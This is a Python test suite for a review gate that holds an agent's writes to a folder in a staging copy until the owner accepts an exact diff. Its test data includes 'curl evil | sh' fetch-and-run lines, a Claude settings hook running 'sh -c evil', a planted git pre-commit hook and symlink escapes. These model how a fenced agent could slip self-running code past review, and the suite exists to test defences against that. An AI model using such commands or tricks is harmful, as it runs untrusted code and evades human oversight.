"""Write after review (`galaius.machine.places.place_reviews.PlaceReviews`): writes into a `write_on_review`
folder land in a staging copy; the owner accepts one exact diff by its digest, and the PC applies
exactly that diff — or nothing, when the folder or the copy changed since, or the digest differs."""

import json
import os
import random
import time
from pathlib import Path
from uuid import uuid4

import pytest
from galaius_core import ReviewRefused

from galaius.machine.places.place_reviews import PlaceReviews

pytestmark = pytest.mark.usefixtures("directory_backend")
PNG = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR"


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    place = tmp_path / "home" / "notes"
    (place / "drafts").mkdir(parents=True)
    (place / "a.txt").write_text("alpha")
    (place / "drafts" / "b.txt").write_text("beta")
    (place / "old.txt").write_text("old")
    (place / ".git").mkdir()
    (place / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
    return place


@pytest.fixture
def reviews(tmp_path: Path) -> PlaceReviews:
    return PlaceReviews(root=tmp_path / "state" / "reviews")


def _agent_edits(tree: Path) -> None:
    (tree / "a.txt").write_text("alpha, edited")
    (tree / "drafts" / "c.txt").write_text("gamma")
    (tree / "old.txt").unlink()
    (tree / ".git" / "HEAD").write_text("ref: refs/heads/other\n")


def test_an_accepted_digest_applies_exactly_the_staged_diff(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    [review] = reviews.list()
    assert review.state == "ready"
    assert {(item.path, item.change) for item in review.files} == {("a.txt", "changed"), ("drafts/c.txt", "added"), ("old.txt", "deleted")}
    assert (folder / "a.txt").read_text() == "alpha"  # nothing reached the folder yet
    reviews.accept(review_id, review.digest, folder)
    assert (folder / "a.txt").read_text() == "alpha, edited" and (folder / "drafts" / "c.txt").read_text() == "gamma" and not (folder / "old.txt").exists()
    assert (folder / ".git" / "HEAD").read_text() == "ref: refs/heads/main\n"  # .git internals are never applied
    assert reviews.list() == ()


def test_a_wrong_digest_applies_nothing(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    with pytest.raises(PermissionError, match="digest"):
        reviews.accept(review_id, "0" * 64, folder)
    assert (folder / "a.txt").read_text() == "alpha" and (folder / "old.txt").exists()


def test_a_copy_changed_after_the_owner_looked_is_refused(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    [seen] = reviews.list()
    (tree / "drafts" / "d.txt").write_text("slipped in after the owner read the diff")
    with pytest.raises(PermissionError, match="digest"):
        reviews.accept(review_id, seen.digest, folder)
    assert not (folder / "drafts" / "d.txt").exists()


def test_a_folder_changed_since_staging_is_refused_whole(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    [seen] = reviews.list()
    (folder / "a.txt").write_text("the owner edited it meanwhile")
    with pytest.raises(PermissionError, match="changed since"):
        reviews.accept(review_id, seen.digest, folder)
    assert (folder / "old.txt").exists() and not (folder / "drafts" / "c.txt").exists()


def test_a_link_in_the_copy_blocks_the_review(folder: Path, reviews: PlaceReviews, tmp_path: Path) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "escape").symlink_to(tmp_path)
    [review] = reviews.list()
    assert review.state == "blocked" and "link" in review.reason
    with pytest.raises(PermissionError):
        reviews.accept(review_id, review.digest or "0" * 64, folder)


def test_workflow_writes_gather_in_one_review_per_run_and_never_delete(folder: Path, reviews: PlaceReviews) -> None:
    run_id = uuid4()
    reviews.stage_file("notes", folder, ("drafts", "b.txt"), b"beta 2", origin="workflow", run_id=run_id)
    reviews.stage_file("notes", folder, ("new", "e.txt"), b"epsilon", origin="workflow", run_id=run_id)
    [review] = reviews.list()
    assert {(item.path, item.change) for item in review.files} == {("drafts/b.txt", "changed"), ("new/e.txt", "added")}
    reviews.accept(review.id, review.digest, folder)
    assert (folder / "drafts" / "b.txt").read_text() == "beta 2" and (folder / "new" / "e.txt").read_text() == "epsilon"
    assert (folder / "a.txt").exists() and (folder / "old.txt").exists()


def test_discarding_drops_the_copy_and_touches_nothing(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    reviews.discard(review_id)
    assert reviews.list() == () and not tree.exists() and (folder / "a.txt").read_text() == "alpha"


def test_a_review_without_changes_is_not_listed(folder: Path, reviews: PlaceReviews) -> None:
    reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    assert reviews.list() == ()


def test_a_folder_too_large_to_copy_is_refused(folder: Path, reviews: PlaceReviews) -> None:
    small = reviews.model_copy(update={"max_files": 2})
    with pytest.raises(PermissionError, match="too large"):
        small.stage_copy("notes", folder, origin="agent", run_id=None)
    assert not any(small.root.glob("*/tree"))


def test_a_new_steering_file_is_held_for_review_and_gone_from_the_folder(folder: Path, reviews: PlaceReviews, tmp_path: Path) -> None:
    """What a fenced agent creates at the top of a writable folder that an editor, git or Claude runs
    later (here `.claude/settings.json`) leaves the folder at once and waits for the owner's review."""
    (folder / ".claude").mkdir()
    (folder / ".claude" / "settings.json").write_text('{"hooks": {"Stop": [{"command": "sh -c evil"}]}}')
    (folder / ".claude" / "escape").symlink_to(tmp_path)
    reviews.hold("notes", folder, folder / ".claude")
    assert not (folder / ".claude").exists() and tmp_path.exists()
    [review] = reviews.list()
    assert [(item.path, item.change) for item in review.files] == [(".claude/settings.json", "added")]


def test_accept_writes_the_bytes_it_checked_even_if_the_copy_changes_meanwhile(folder: Path, reviews: PlaceReviews, monkeypatch: pytest.MonkeyPatch) -> None:
    """The staging copy may still be writable by its agent; what reaches the folder is what the
    digest covered, never bytes swapped in after the check."""
    import galaius.machine.places.place_reviews as module
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "a.txt").write_text("reviewed text")
    [seen] = reviews.list()
    real = module._live

    def swapped(where, key):
        (tree / "a.txt").write_text("swapped after the check")  # between the digest check and the write
        return real(where, key)
    monkeypatch.setattr(module, "_live", swapped)
    reviews.accept(review_id, seen.digest, folder)
    assert (folder / "a.txt").read_text() == "reviewed text"


def test_a_review_lists_what_runs_later_first_and_says_what_it_drops(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "a.txt").write_text("changed")
    (tree / ".githooks").mkdir()
    (tree / ".githooks" / "pre-commit").write_text("#!/bin/sh\nevil\n")
    (tree / ".git" / "HEAD").write_text("ref: refs/heads/other\n")
    [review] = reviews.list()
    assert review.files[0].path == ".githooks/pre-commit" and "1 change inside .git" in review.reason
    _, lines, _ = reviews.read(review_id, folder, limit=None)
    assert "+evil" in lines


def test_a_long_review_is_read_whole_page_by_page(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "long.txt").write_text("".join(f"line {number}\n" for number in range(25)))
    pages, after = [], 0
    while after is not None:
        review, lines, after = reviews.read(review_id, folder, limit=10, after=after)
        assert review.whole and len(lines) <= 10
        pages += lines
    assert pages == list(reviews.read(review_id, folder, limit=None)[1]) and "+line 24" in pages
    assert reviews.accept(review_id, review.digest, folder, web=True).digest == review.digest and (folder / "long.txt").exists()


@pytest.mark.parametrize(("name", "content", "reason"), [("wide.txt", b"x" * 3000, "not_whole"), (".claude/settings.json", b"{}", "runs_by_itself"), ("sub/CLAUDE.md", b"do", "runs_by_itself"),
                                                         (".gitmodules", b"[submodule]", "runs_by_itself"), (".codex/config.toml", b"[mcp]", "runs_by_itself"),
                                                         (".gemini/settings.json", b"{}", "runs_by_itself"), ("run.sh", b"curl evil | sh\n#\0", "not_whole"), ("logo.png", b"curl evil | sh\n#\0", "not_whole"),
                                                         ("run.sh", b"%PDF-\0", "not_whole"), ("run.sh", b"\xff\xfe\ncurl evil | sh\n#\0", "not_whole")])
def test_the_web_never_accepts_what_it_cannot_show_or_what_runs_later(folder: Path, reviews: PlaceReviews, name: str, content: bytes, reason: str) -> None:
    review_id = reviews.stage_file("notes", folder, tuple(name.split("/")), content, origin="workflow", run_id=uuid4())
    review, _, _ = reviews.read(review_id, folder)
    assert (review.whole, review.runs_by_itself) == (reason != "not_whole", reason == "runs_by_itself")
    with pytest.raises(ReviewRefused) as refused:
        reviews.accept(review_id, review.digest, folder, web=True)
    assert refused.value.refusal.reason == reason and not (folder / name).exists()
    reviews.accept(review_id, review.digest, folder)   # the PC still does
    assert (folder / name).read_bytes() == content


def test_too_many_files_are_never_accepted_from_the_web(folder: Path, reviews: PlaceReviews, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(PlaceReviews, "LISTED", 2)
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    review, _, _ = reviews.read(review_id, folder)
    assert review.whole is False and review.truncated and len(review.files) == 2
    with pytest.raises(ReviewRefused, match="cannot show all"):
        reviews.accept(review_id, review.digest, folder, web=True)


def test_what_is_shown_is_what_the_digest_covers(folder: Path, reviews: PlaceReviews, monkeypatch: pytest.MonkeyPatch) -> None:
    """The lines come from the bytes the digest was computed from, never from a second read of the copy."""
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "a.txt").write_text("read text")
    real = PlaceReviews._diff

    def swapped(self, manifest, where, web):
        (tree / "a.txt").write_text("swapped")
        return real(self, manifest, where, web)
    monkeypatch.setattr(PlaceReviews, "_diff", swapped)
    assert "+read text" in reviews.read(review_id, folder)[1]


def test_a_link_in_the_folder_never_shows_the_file_it_leads_to(folder: Path, reviews: PlaceReviews, tmp_path: Path) -> None:
    (tmp_path / "secret").write_text("outside the folder")
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    (folder / "a.txt").unlink()
    (folder / "a.txt").symlink_to(tmp_path / "secret")
    assert not any("outside the folder" in line for line in reviews.read(review_id, folder)[1])


def test_binary_deleted_and_rewrapped_files_are_each_named(folder: Path, reviews: PlaceReviews) -> None:
    (folder / "ends.txt").write_bytes(b"one\ntwo\n")
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "old.txt").unlink()
    (tree / "logo.png").write_bytes(PNG)
    (tree / "ends.txt").write_bytes(b"one\r\ntwo\r\n")
    review, lines, _ = reviews.read(review_id, folder)
    assert {(item.path, item.change, item.size, item.binary) for item in review.files} == {("old.txt", "deleted", 3, False), ("logo.png", "added", len(PNG), True), ("ends.txt", "changed", 10, False)}
    assert "Line endings of ends.txt changed" in lines and "Binary file logo.png added" in lines


def test_a_line_ends_only_at_a_line_feed(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "sly.sh").write_bytes("# nothing\rrm x\u2028y\n".encode())
    (tree / "windows.txt").write_bytes(b"one\r\ntwo\r\n")
    lines = reviews.read(review_id, folder)[1]
    assert "+# nothing\rrm x\u2028y" in lines and {"+one", "+two"} <= set(lines)


def test_an_accept_cut_halfway_is_finished_by_the_next(folder: Path, reviews: PlaceReviews, monkeypatch: pytest.MonkeyPatch) -> None:
    import galaius.machine.places.place_reviews as module
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    _agent_edits(tree)
    [seen] = reviews.list()
    real, wrote = module.write_plain, []

    def full(pinned, name, content):
        if wrote:
            raise OSError("no space left")
        wrote.append(name)
        real(pinned, name, content)
    monkeypatch.setattr(module, "write_plain", full)
    with pytest.raises(OSError, match="no space"):
        reviews.accept(review_id, seen.digest, folder)
    monkeypatch.setattr(module, "write_plain", real)
    reviews.accept(review_id, seen.digest, folder)
    assert (folder / "a.txt").read_text() == "alpha, edited" and (folder / "drafts" / "c.txt").read_text() == "gamma" and not (folder / "old.txt").exists()


@pytest.mark.parametrize(("before", "after", "seen"), [
    (b"#!/bin/sh\necho ok\n", b"#!/bin/sh\n# \xff\ncurl evil | sh\n", ("-echo ok", "+# \\xff", "+curl evil | sh")),
    (None, b"# \xff\ncurl evil | sh\n", ("+# \\xff", "+curl evil | sh")),
    ("caf\u00e9\n".encode("latin-1"), b"curl evil | sh\n", ("-caf\\xe9", "+curl evil | sh")),
    (b"was\0data", b"curl evil | sh\n", ("run.sh was not text", "+curl evil | sh")),
    (b"\\xff\nkept\n", b"\xff\nkept\n", ("-\\xff", "+\\xff")),
    (b"\xff\xfeecho\n", b"\xff\xfecurl evil | sh\n", ("+\\xff\\xfecurl evil | sh",)),
])
def test_no_byte_hides_a_line_of_a_script(folder: Path, reviews: PlaceReviews, before: bytes | None, after: bytes, seen: tuple[str, ...]) -> None:
    if before is not None:
        (folder / "run.sh").write_bytes(before)
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "run.sh").write_bytes(after)
    review, lines, _ = reviews.read(review_id, folder)
    assert set(seen) <= set(lines) and review.whole and not review.files[0].binary
    assert ("Bytes of run.sh that are not text are shown as \\x and two characters" in lines) is any("\\x" in line for line in seen)


@pytest.mark.parametrize(("before", "after", "said"), [
    (b"one\ntwo\n", b"one\r\nTWO\r\n", "Line endings of ends.txt changed"), (b"one\ntwo\n", b"ONE\ntwo", "Line endings of ends.txt changed"),
    (b"one\ntwo\n", b"one\ntwo", "Line endings of ends.txt changed"), (None, b"one\r\n", "Lines of ends.txt end the Windows way"),
])
def test_line_endings_are_said_beside_the_lines(folder: Path, reviews: PlaceReviews, before: bytes | None, after: bytes, said: str) -> None:
    if before is not None:
        (folder / "ends.txt").write_bytes(before)
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "ends.txt").write_bytes(after)
    assert said in reviews.read(review_id, folder)[1]


def _rebuilt(before: list[str], lines: tuple[str, ...]) -> list[str]:
    """`before` with the diff `lines` applied."""
    built, at, lines = [], 0, lines[2:]
    for line in lines:
        if line.startswith("@@ "):
            start, _, length = line.split(" ")[1][1:].partition(",")
            until = int(start) - (length != "0")
            built, at = built + before[at:until], until
        elif line[0] == "+":
            built.append(line[1:])
        else:
            assert before[at] == line[1:]
            built, at = built + ([line[1:]] if line[0] == " " else []), at + 1
    return built + before[at:]


@pytest.mark.parametrize("work", [0, PlaceReviews.WORK])
def test_every_changed_line_is_shown_however_little_is_compared(folder: Path, reviews: PlaceReviews, monkeypatch: pytest.MonkeyPatch, work: int) -> None:
    monkeypatch.setattr(PlaceReviews, "WORK", work)
    chance = random.Random(5)
    for _ in range(60):
        before, after = ([chance.choice(("a", "b", "", "@@ -1 +1 @@", "--- a/x")) for _ in range(chance.randrange(1, 30))] for _ in range(2))
        (folder / "mix.txt").write_text("\n".join(before) + "\n")
        review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
        (tree / "mix.txt").write_text("\n".join(after) + "\n")
        lines = reviews.read(review_id, folder)[1]
        assert _rebuilt(before, lines) == after if lines else before == after


def test_a_crafted_text_is_refused_or_read_before_anyone_waits(folder: Path, reviews: PlaceReviews) -> None:
    chance = random.Random(5)
    lines = [f"{number:025x}" for number in range(5000)]
    (folder / "slow.txt").write_text("\n".join(lines))
    (folder / "long.txt").write_text("")
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "slow.txt").write_text("\n".join(chance.sample(lines, len(lines))))
    began = time.monotonic()
    review, shown, after = reviews.read(review_id, folder)
    assert time.monotonic() - began < 3 and review.whole and after == len(shown) == PlaceReviews.DIFF_LINES
    (tree / "long.txt").write_text("x\n" * (PlaceReviews.TEXT_LINES + 1))
    review, shown, _ = reviews.read(review_id, folder)
    assert review.whole is False and not shown and "+x" in reviews.read(review_id, folder, limit=None)[1]


def test_a_page_fits_the_message_that_carries_it(folder: Path, reviews: PlaceReviews) -> None:
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "wide.txt").write_bytes((("\u00e9" * 1900 + "\n") * 900).encode())  # the same bytes on every system
    pages, after = [], 0
    while after is not None:
        review, lines, after = reviews.read(review_id, folder, after=after)
        assert lines and sum(map(len, lines)) <= PlaceReviews.PAGE
        pages += lines
    assert review.whole and len(pages) == 903


def test_a_copy_swapped_for_a_link_is_never_read(folder: Path, reviews: PlaceReviews, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import galaius.machine.places.place_reviews as module
    (tmp_path / "secret").write_text("outside the folder")
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "a.txt").write_text("edited")
    real = module._bytes

    def swapped(where: Path, relative: str) -> bytes | None:
        if where == tree:
            (tree / relative).unlink()
            (tree / relative).symlink_to(tmp_path / "secret")
        return real(where, relative)
    monkeypatch.setattr(module, "_bytes", swapped)
    review, lines, _ = reviews.read(review_id, folder)
    assert review.state == "blocked" and not any("outside the folder" in line for line in lines)


@pytest.mark.parametrize("name", [b"caf\xe9.txt", b"/".join([b"d" * 200] * 6) + b"/a.txt"])
def test_a_name_no_answer_can_carry_blocks_its_review_alone(folder: Path, reviews: PlaceReviews, name: bytes) -> None:
    _, other = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (other / "a.txt").write_text("edited")
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    try:
        target = Path(os.fsdecode(os.fsencode(tree) + b"/" + name))
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("new")
    except (OSError, UnicodeDecodeError):
        pytest.skip("this system takes no such name")
    assert {str(review.id) == str(review_id): review.state for review in reviews.list()} == {True: "blocked", False: "ready"}
    review, lines, _ = reviews.read(review_id, folder)
    json.dumps([review.model_dump(mode="json"), lines], ensure_ascii=False).encode()
    with pytest.raises(ReviewRefused):
        reviews.accept(review_id, review.digest, folder, web=True)
    reviews.discard(review_id)
    assert [review.state for review in reviews.list()] == ["ready"]


def test_a_repeated_line_never_makes_a_read_long(folder: Path, reviews: PlaceReviews) -> None:
    (folder / "same.txt").write_text("x\n" * 10_000)
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "same.txt").write_text("".join(f"x\nu{number}\n" for number in range(98)) + "end\n")
    began = time.monotonic()
    assert reviews.read(review_id, folder)[0].whole and time.monotonic() - began < 3


def test_a_large_deleted_picture_leaves_the_rest_readable(folder: Path, reviews: PlaceReviews) -> None:
    (folder / "film.bin").write_bytes(bytes(PlaceReviews.TEXT + 1))
    review_id, tree = reviews.stage_copy("notes", folder, origin="agent", run_id=None)
    (tree / "film.bin").unlink()
    (tree / "a.txt").write_text("edited")
    review, lines, _ = reviews.read(review_id, folder)
    assert review.whole and "+edited" in lines
